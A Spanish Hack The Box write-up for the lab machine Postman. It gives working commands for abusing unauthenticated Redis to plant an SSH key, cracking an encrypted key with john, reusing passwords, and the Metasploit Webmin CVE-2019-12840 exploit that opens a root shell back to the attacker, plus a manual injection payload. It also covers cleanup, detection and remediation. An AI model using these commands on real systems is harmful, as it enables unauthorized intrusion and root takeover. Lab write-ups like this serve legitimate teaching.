---
title: "HTB — Postman"
date: 2026-12-15 14:30:00 -0500
categories: [Writeups, HTB]
tags: [htb, linux, redis, ssh, john, password-reuse, webmin, metasploit, cve-2019-12840, privesc]
description: "Redis sin autenticación para escribir una clave SSH, una clave privada cifrada olvidada en /opt, reutilización de contraseñas y el RCE de Package Updates de Webmin 1.910 para llegar a root."
logo: logo.png
image:
  path: banner.png
  alt: "Postman — Hack The Box"
---

## Resumen

| Campo | Valor |
| --- | --- |
| Plataforma | Hack The Box |
| SO | Linux (Ubuntu) |
| Dificultad | Fácil |
| IP | `<IP_POSTMAN>` |
| Técnicas | Redis sin autenticación · Escritura de `authorized_keys` vía `CONFIG SET` · Crackeo de clave SSH con john · Reutilización de contraseñas · Webmin Package Updates RCE (CVE-2019-12840) |

Redis 4.0.9 está expuesto sin contraseña, lo que permite cambiar el directorio donde guarda su base de datos y volcarla como `authorized_keys` del usuario `redis`, con nuestra clave pública dentro. Desde esa shell aparece una copia de seguridad de la clave privada de `Matt`, cifrada con una passphrase débil que cae con john. SSH está prohibido para `Matt`, pero `su` no. La misma contraseña sirve en Webmin 1.910, cuyo módulo de actualización de paquetes permite inyectar comandos que se ejecutan como root.

> [!note] Cadena de ataque
> Redis sin auth → `authorized_keys` de `redis` → SSH como `redis` → `/opt/id_rsa.bak` → john → `su Matt` → misma contraseña en Webmin → Package Updates RCE → root.

## Reconocimiento

```bash
sudo nmap -p- --min-rate 5000 -sS -Pn -n -oN all-ports.txt <IP_POSTMAN>
nmap -sCV -p22,80,6379,10000 -oN services.txt <IP_POSTMAN>
```

| Puerto | Servicio | Notas |
| --- | --- | --- |
| 22/tcp | SSH | OpenSSH 7.6p1 (Ubuntu) |
| 80/tcp | HTTP | Apache 2.4.29, web estática "The Cyber Geek's Personal Website" |
| 6379/tcp | Redis | Redis 4.0.9 |
| 10000/tcp | HTTP(S) | MiniServ 1.910 (Webmin) |

La web del puerto 80 no lleva a ningún sitio. Los dos puertos interesantes son Redis, que casi nunca debería verse desde fuera, y Webmin, con una versión concreta que buscar en exploits conocidos.

> [!tip] Think dumber
> Antes de fuzzear la web, mirar los servicios raros. Un Redis expuesto es casi siempre la entrada.

## Foothold

### Redis sin autenticación

```bash
redis-cli -h <IP_POSTMAN>
<IP_POSTMAN>:6379> info server
# redis_version:4.0.9
<IP_POSTMAN>:6379> config get dir
# 1) "dir"
# 2) "/var/lib/redis"
```

Responde sin pedir contraseña y permite `CONFIG`. El directorio de trabajo es `/var/lib/redis`, el home del usuario `redis`, así que basta con que exista `.ssh` dentro (en esta máquina existe) para dejar ahí un `authorized_keys`.

### Escribir la clave SSH con CONFIG SET

Redis guarda su base de datos en `dir/dbfilename` cuando se ejecuta `SAVE`. Si metemos nuestra clave pública como valor de una clave y cambiamos la ruta del volcado, el fichero resultante contiene la clave entre bytes binarios. Las líneas en blanco alrededor hacen que `sshd` la lea como una línea válida.

```bash
ssh-keygen -t ed25519 -f postman_key -N ''
(echo -e "\n\n"; cat postman_key.pub; echo -e "\n\n") > spaced_key.txt

redis-cli -h <IP_POSTMAN> flushall
cat spaced_key.txt | redis-cli -h <IP_POSTMAN> -x set ssh_key
redis-cli -h <IP_POSTMAN> config set dir /var/lib/redis/.ssh
redis-cli -h <IP_POSTMAN> config set dbfilename authorized_keys
redis-cli -h <IP_POSTMAN> save
# OK

ssh -i postman_key redis@<IP_POSTMAN>
redis@Postman:~$ id
# uid=107(redis) gid=114(redis) groups=114(redis)
```

> [!warning] `flushall` en un entorno real
> En un laboratorio da igual, pero en un pentest `flushall` borra todos los datos de Redis. Fuera del lab, mejor no vaciar la base y aceptar que el `authorized_keys` tenga más basura, o directamente no usar esta técnica sin permiso explícito.

### Clave privada olvidada en /opt

El historial del propio usuario `redis` da la pista:

```bash
redis@Postman:~$ cat ~/.bash_history
# ...
# cat /opt/id_rsa.bak
# ...
redis@Postman:~$ ls -l /opt/id_rsa.bak
# -rwxr-xr-x 1 Matt Matt 1743 ... /opt/id_rsa.bak
```

Es una clave RSA legible por todos, de `Matt`, cifrada:

```text
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: DES-EDE3-CBC,...
```

### Crackear la passphrase

```bash
ssh2john id_rsa.bak > id_rsa.hash
john id_rsa.hash --wordlist=/usr/share/wordlists/rockyou.txt
# <PASS_MATT>      (id_rsa.bak)
```

### SSH denegado, su permitido

Con la clave y la passphrase, SSH como `Matt` se cierra nada más autenticar. El motivo está en la configuración de `sshd`:

```bash
redis@Postman:~$ grep -i deny /etc/ssh/sshd_config
# DenyUsers Matt
```

Pero la passphrase de la clave es también la contraseña del usuario, y `DenyUsers` solo afecta a SSH:

```bash
redis@Postman:~$ su Matt
Password: <PASS_MATT>
Matt@Postman:/var/lib/redis$ id
# uid=1000(Matt) gid=1000(Matt) groups=1000(Matt)
```

La flag de usuario está en `/home/Matt/user.txt`.

> [!tip] Passphrase = contraseña
> Una passphrase crackeada es una contraseña más: probarla con `su`, `sudo` y cualquier panel web de la máquina.

## Escalada

### Webmin 1.910

`sudo -l` no da nada para `Matt`, pero Webmin en el puerto 10000 (por HTTPS) acepta `Matt:<PASS_MATT>`. Dentro, el usuario tiene acceso al módulo **System → Software Package Updates**.

Webmin 1.910 y anteriores tienen una inyección de comandos autenticada en ese módulo (CVE-2019-12840): el parámetro `u` de `/package-updates/update.cgi` se pasa a la shell sin sanear. Como el proceso de Webmin corre como root, el comando inyectado también.

### Explotación con Metasploit

```text
msf6 > use exploit/linux/http/webmin_package_updates_rce
msf6 exploit(...) > set RHOSTS <IP_POSTMAN>
msf6 exploit(...) > set RPORT 10000
msf6 exploit(...) > set SSL true
msf6 exploit(...) > set USERNAME Matt
msf6 exploit(...) > set PASSWORD <PASS_MATT>
msf6 exploit(...) > set LHOST <IP_ATACANTE>
msf6 exploit(...) > run

# [*] Command shell session 1 opened
id
# uid=0(root) gid=0(root) groups=0(root)
```

Con esto ya se puede leer `/root/root.txt`.

> [!note] Sin Metasploit
> El exploit se reduce a un POST autenticado a `/package-updates/update.cgi` con un payload en `u` (por ejemplo `u=acl/apt&u=$(comando)`, con el comando codificado). Útil saberlo para entornos donde no se pueda usar msf.

## Limpieza

Cambios que dejé en la máquina y cómo deshacerlos:

```bash
# Como redis: quitar nuestra clave (o el fichero entero, que no existía antes)
rm /var/lib/redis/.ssh/authorized_keys

# Restaurar la configuración de Redis y borrar la clave que creamos
redis-cli -h <IP_POSTMAN> config set dir /var/lib/redis
redis-cli -h <IP_POSTMAN> config set dbfilename dump.rdb
redis-cli -h <IP_POSTMAN> del ssh_key
```

> [!tip] En el informe
> Documentar cada cambio (ficheros creados, configuración alterada, datos borrados con `flushall`) y si se pudo revertir. Es lo que espera el cliente y lo que se valora en el examen.

## Lecciones aprendidas

- **Redis expuesto sin auth = escritura de ficheros** como el usuario `redis`: `authorized_keys`, webshells si hay un docroot escribible o cron, según la ruta.
- **Mirar el `.bash_history` de cada usuario** que comprometemos. Aquí señalaba directamente la clave en `/opt`.
- **Buscar copias de seguridad** (`*.bak`, `/opt`, `/var/backups`) legibles por todos.
- **`ssh2john` + rockyou** para claves cifradas; la passphrase suele reutilizarse como contraseña.
- **Si SSH falla tras autenticar, leer `sshd_config`.** `DenyUsers` / `AllowUsers` no impiden `su`.
- **Probar las credenciales en cada servicio**, sobre todo paneles de administración como Webmin.
- **Versión exacta → exploit conocido.** MiniServ 1.910 en el banner de nmap era la pista para root.

## Cadena de ataque

```text
nmap → Redis 4.0.9 (6379) sin auth + Webmin 1.910 (10000)
  → redis-cli: set ssh_key + config set dir /var/lib/redis/.ssh + dbfilename authorized_keys + save
  → SSH como redis
  → .bash_history → /opt/id_rsa.bak (clave de Matt cifrada)
  → ssh2john + john (rockyou) → <PASS_MATT>
  → SSH bloqueado por DenyUsers Matt → su Matt
  → Matt:<PASS_MATT> en Webmin
  → Package Updates RCE (CVE-2019-12840) → root
```

## Visión defensiva

- **Detección:** conexiones externas al 6379; comandos `CONFIG SET dir` / `dbfilename` y `SAVE` en Redis (con `MONITOR` o logs de auditoría); creación o modificación de `authorized_keys` en homes de cuentas de servicio; `su` desde cuentas de servicio a usuarios humanos; peticiones a `/package-updates/update.cgi` con metacaracteres de shell en `u`.
- **Mitigación:** Redis en `bind 127.0.0.1` con `requirepass` / ACLs y `protected-mode yes`; renombrar o deshabilitar `CONFIG`; no dejar claves privadas en rutas legibles; contraseñas distintas por servicio; actualizar Webmin y no exponer su panel.

## Remediación

| Hallazgo | Riesgo | Recomendación |
| --- | --- | --- |
| Redis expuesto a la red sin autenticación | Crítico | Escuchar solo en localhost o tras firewall; `requirepass`/ACLs; deshabilitar `CONFIG` con `rename-command`; ejecutar con un usuario sin home ni shell |
| Copia de la clave privada de `Matt` legible por todos en `/opt` | Alto | Eliminar la copia; permisos `600` en claves; no guardar backups de credenciales en rutas compartidas |
| Passphrase débil, crackeable con rockyou | Alto | Política de contraseñas robustas; passphrases largas y únicas |
| Reutilización de la passphrase como contraseña del sistema y de Webmin | Alto | Contraseñas únicas por servicio; MFA en el panel de administración |
| Webmin 1.910 vulnerable a CVE-2019-12840 (RCE como root) | Crítico | Actualizar a una versión corregida; limitar el acceso al puerto 10000 a una red de administración; quitar a usuarios no administradores el módulo de actualizaciones |

## Referencias

- [Postman — Hack The Box](https://app.hackthebox.com/machines/Postman)
- [Redis security](https://redis.io/docs/latest/operate/oss_and_stack/management/security/)
- [CVE-2019-12840 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2019-12840)
- [Metasploit: webmin_package_updates_rce](https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/linux/http/webmin_package_updates_rce.rb)
